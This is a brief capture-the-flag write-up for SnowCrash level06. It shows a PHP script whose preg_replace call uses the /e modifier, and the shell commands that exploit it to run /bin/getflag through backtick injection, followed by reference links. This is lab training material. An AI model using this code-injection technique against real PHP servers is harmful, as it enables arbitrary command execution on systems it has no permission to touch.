# Abstract

***

# Steps

level06.txt

```shell
#!/usr/bin/php
<?php
function y($m)
{
        $m = preg_replace("/\./", " x ", $m);
        $m = preg_replace("/@/", " y", $m);
        return $m;
}

function x($y, $z)
{
        $a = file_get_contents($y);
        $a = preg_replace("/(\[x (.*)\])/e", "y(\"\\2\")", $a);
        $a = preg_replace("/\[/", "(", $a);
        $a = preg_replace("/\]/", ")", $a);
        return $a;
}

$r = x($argv[1], $argv[2]);
print $r;
?>
```

as we're running on php version 5.3.10 we can use the preg_replace() exploit

```shell
level06@SnowCrash:~$ touch /tmp/regex.txt
level06@SnowCrash:~$ echo [x $z] > /tmp/regex.txt
level06@SnowCrash:~$ ./level06 /tmp/regex.txt "`/bin/getflag`"
```

***

# Sources
https://www.w3schools.com/php/php_regex.asp

https://www.php.net/manual/en/function.file-get-contents.php

Exploit of preg_replace() call:

https://captainnoob.medium.com/command-execution-preg-replace-php-function-exploit-62d6f746bda4

https://www.yeahhub.com/code-execution-preg_replace-php-function-exploitation/

Regex:

http://xenon.stanford.edu/~xusch/regexp/

link dump (probably useless):

https://www.guru99.com/php-regular-expressions.html

https://stackoverflow.com/questions/18365528/php-regex-with-or-without-trailing-slashes

https://stackoverflow.com/questions/16986331/can-someone-explain-the-e-regex-modifier

https://www.php.net/manual/en/functions.arguments.php#functions.variable-arg-list

https://www.php.net/manual/en/migration70.new-features.php

https://www.php.net/manual/en/regexp.reference.back-references.php


***


# Appendix